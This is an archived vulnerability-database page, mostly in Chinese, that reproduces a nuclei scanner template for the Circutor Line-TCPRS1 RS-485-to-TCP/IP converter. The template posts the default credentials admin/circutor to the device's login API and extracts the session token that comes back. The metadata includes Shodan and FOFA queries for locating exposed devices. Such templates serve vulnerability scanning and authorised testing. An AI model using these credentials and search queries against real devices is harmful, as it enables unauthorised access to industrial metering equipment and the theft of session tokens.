---
title: 'circutor-default-login: Circutor Line-TCPRS1 - Default Login'
cve: ''
severity: 高危
type: ''
vendor: circutor
product: circutor-default-login
published: '2026-03-25'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/circutor/circutor-default-login.yaml
biupoc_url: https://poc.biu.life/ti/2T4RSsGvbLIvjf6KpFIYe40e8F-n-OPs0FQL0D5myIVa_9WMR2EcpPh-ci2cY5thbfVQMP4P0ITFPH3_vUzgOJcj8ZZ6TqskDA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/circutor/circutor-default-login.yaml
- https://cloud.projectdiscovery.io/?template=circutor-default-login
- https://circutor.com/docs/MD22_Line-TCPRS1_M62411._EN.pdf
- https://docs.circutor.com/docs/M296A01-60.pdf
- https://www.scribd.com/document/882883727/TCPRS1-User-Manual
- https://circutor.com/en/products/measurement-and-control/fixed-power-analyzers/product/M62411./
- https://docs.circutor.com/docs/M239B01-03.pdf
- https://manuals.plus/circutor/tcprs1-rs-485-to-tcpip-converter-manual
- https://device.report/manual/5214892
- https://circutor.com/pdf/pdfdatasheet.php?lang=en&prod=M62411.
---

# circutor-default-login: Circutor Line-TCPRS1 - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2T4RSsGvbLIvjf6KpFIYe40e8F-n-OPs0FQL0D5myIVa_9WMR2EcpPh-ci2cY5thbfVQMP4P0ITFPH3_vUzgOJcj8ZZ6TqskDA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：circutor-default-login
- **收录日期**：2026-03-25
- **PoC 状态**：Public

## 描述

A default login was discovered on a Circutor Line-TCPRS1 device. An attacker can obtain access to user accounts, access sensitive information, modify data, and execute unauthorized operations.

## PoC

```yaml
id: circutor-default-login

info:
  name: Circutor Line-TCPRS1 - Default Login
  author: s4e-io
  severity: high
  description: |
    A default login was discovered on a Circutor Line-TCPRS1 device. An attacker can obtain access to user accounts, access sensitive information, modify data, and execute unauthorized operations.
  reference:
    - https://circutor.com/en/products/line-tcprs1/
  metadata:
    verified: true
    max-request: 1
    vendor: circutor
    product: line-tcprs1
    shodan-query: http.html:"Line-TCPRS1"
    fofa-query: body="Line-TCPRS1"
  tags: circutor,iot,tcprs1,default-login,vuln

http:
  - raw:
      - |
        POST /api/v1/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json;charset=UTF-8

        {"Username":"{{username}}","Password":"{{password}}"}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - circutor

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - '"Token"\s*:\s*"eyJ[a-zA-Z0-9]{10,}\.eyJ[a-zA-Z0-9]{10,}\.[a-zA-Z0-9_\-]{10,}"'

      - type: word
        part: header
        words:
          - 'application/json'

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        part: body
        name: token
        group: 1
        regex:
          - '"Token"\s*:\s*"(eyJ[a-zA-Z0-9]{10,}\.eyJ[a-zA-Z0-9]{10,}\.[a-zA-Z0-9_\-]{10,})"'
# digest: 4a0a004730450220240a50a5d167e7e3b6b4982953fabc4dbfad252536e92c742a71696a54305be6022100d317683600ba6e8100434c181379992b44037208e3b098d85e7d5b7c6abbc810:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_circutor-default-login-circutor-line-tcprs1-default-login.yaml`](../../pocs/2026/2026_circutor-default-login-circutor-line-tcprs1-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/circutor/circutor-default-login.yaml
- https://cloud.projectdiscovery.io/?template=circutor-default-login
- https://circutor.com/docs/MD22_Line-TCPRS1_M62411._EN.pdf
- https://docs.circutor.com/docs/M296A01-60.pdf
- https://www.scribd.com/document/882883727/TCPRS1-User-Manual
- https://circutor.com/en/products/measurement-and-control/fixed-power-analyzers/product/M62411./
- https://docs.circutor.com/docs/M239B01-03.pdf
- https://manuals.plus/circutor/tcprs1-rs-485-to-tcpip-converter-manual
- https://device.report/manual/5214892
- https://circutor.com/pdf/pdfdatasheet.php?lang=en&prod=M62411.
